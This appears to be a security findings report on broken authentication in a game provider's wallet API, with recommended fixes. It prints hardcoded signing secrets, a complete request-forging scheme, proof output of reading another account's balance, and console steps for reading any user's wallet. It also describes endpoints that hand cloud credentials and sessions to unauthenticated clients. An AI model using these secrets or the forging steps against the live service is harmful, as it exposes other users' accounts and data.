# Game provider wallet — findings (Big Star / Hiveplay "GreedyBanker" game 851)

Date: 2026-11-24 · Scope: own test accounts 60080090 / 70036713 only.

## 1. CRITICAL — wallet API can be forged for any user (broken authentication)

The app mints a launch URL for the provider game (`hiveplaygame.com` / `api2025.raintuzi88.com`).
The game client then talks to the provider wallet API:

    POST https://api2025.raintuzi88.com/v1/h5-game/getBalance
    POST https://api2025.raintuzi88.com/v1/h5-game/get-sts-token
    POST https://api2025.raintuzi88.com/v1/h5-game/login
    POST https://api2025.raintuzi88.com/v1/h5-game/dataReport
    POST https://api2025.raintuzi88.com/v1/h5-game/gameRecords

Requests are `{"data": "<AES ciphertext><layout suffix>"}` and are **signed with MD5 using an
`appSecret` that is hardcoded in the public game JavaScript**.

### Leaked key material (from `assets/main/index.js` of the public game)

    appID      = 300000
    appSecret  = F3A79528C4C803C940E061F8EDB3F0C7
    customKey  = B805E08566288D0105F6F79297D1BF84   (also the request layout suffix)

### Scheme

    plaintext  = base64(JSON(payload))
    key        = appSecret.substr(g,16).toLowerCase()   // g = 0..15, sent in clear in the body
    ciphertext = AES-128-ECB / PKCS7
    data       = ciphertext + customKey[0:6] + ("0"+g)[-2:] + customKey[6:21] + appID + customKey[21:]
    sign       = md5("appid=" + appID + "&" + sorted("k=v") + "&appsecret=" + appSecret)

ECB mode, a 16-char key slice with the offset transmitted in plaintext, and the signing secret in
the client = the whole scheme is reversible and re-forgeable.

### Proof (executed)

Take one genuine `getBalance` request from our own session, decrypt it, change only `bizUid`,
recompute `sign`, re-encrypt and send:

    replay unchanged     -> {"bizUid":"60080090","balance":4770}
    bizUid = 70036713    -> {"bizUid":"70036713","balance":6859}    <-- another account's wallet
    bizUid = 123456      -> {"code":"30051","msg":"tpyLogin Error"} (only fails for non-existent users)

The server never checks that `ss_token`/`access_token` belong to the `bizUid` being requested.
→ **Any user's game wallet ("coins") can be read**, and the same signing/hardcoded-secret scheme is
used by every provider endpoint.

Scripts: `attack/game_wallet.js`, `attack/game_replay.js`, `attack/game_forge.js`,
`attack/game_takeover.js`, `attack/game_endpoints.js`.

## 2. HIGH — cloud credentials handed to unauthenticated clients

`POST /v1/h5-game/get-sts-token` returns a live Aliyun STS triple
(`AccessKeyId`, `AccessKeySecret`, `SecurityToken`, expiry) to whoever can speak the API —
and the API is open because of finding #1. These credentials were **not used** in testing
(third-party cloud infra); they must be rotated and the endpoint must require a real backend-to-backend
credential.

## 3. MEDIUM — session minting for arbitrary users without auth

`POST https://bigstarvoice.online/hiveplay_session.php {user_id, game_id}` returns a valid provider
launch URL/session code for **any** `user_id`, with no authentication. LeaderCC is the same
(`leadercc_session.php`) and also returns a signed `token=<uid>.<expiry>.<hmac>`.
Combined with #1 this means a game session and the wallet behind it are reachable for arbitrary users.

## 4. Observations / negatives

- `getBalance` is the only wallet read that answered; `transfer/bet/settle/recharge/addBalance/...`
  do not exist as API paths (all 404), so a direct "add coins" call was not found.
- The `getBalance` value returned to the game is the provider-side balance; editing the balance in
  the browser/network tab only changes what the page displays — it does not credit the app account.
- Game outcome/RNG is generated provider-side (server-authoritative); no client seed or prediction
  vector was found, so "predict next result" is not feasible from the client.
- `sud_games_status.php` still leaks the SUD app_id/app_key, and the SUD kill switch (`enabled:false`)
  is not enforced at `sud_big_eater_bet.php`.

## How to test it in the dashboard

A dedicated tab **🎯 Game Wallet** exists at http://localhost:31337/ (source: `attack/console/public/game.js`,
server crypto: `attack/console/server.mjs` → `/api/game/session`, `/api/game/balance`, `/api/game/decrypt`).

1. **Mint a session** — pick `user_id` + `game_id` (851) → the tab shows a real provider launch URL for that user.
2. **Get tokens** — press *Open the game to capture tokens*, play/open the game once, then:
   - either paste `ss_token` + `access_token` into step 2, or
   - paste the whole `{"data":"…"}` body of `/v1/h5-game/getBalance` into the textarea and press **Decrypt pasted body**.
     The console decrypts it (key offset `g` is read from the body) and fills both tokens.
3. **Read the wallet** — set `bizUid` to any user id and press **Read wallet**, or **Compare both accounts**.
   Verified result: request made with 60080090's tokens returned
   `60080090 = 4,770` and `70036713 = 6,859` — same tokens, different `bizUid`, signature recomputed locally.

## Recommended fixes

1. Move signing and AES to the backend; never ship `appSecret`/`customKey` to clients.
2. Bind `ss_token`/`access_token` to `bizUid` server-side and reject mismatches.
3. Add server-side authentication to `hiveplay_session.php` / `leadercc_session.php` (require the
   user's login token and derive `user_id` from it).
4. Stop returning cloud STS tokens to clients; use a backend proxy with scoped, short-lived
   credentials.
5. Rotate `appSecret`, `customKey`, and the leaked STS credentials.
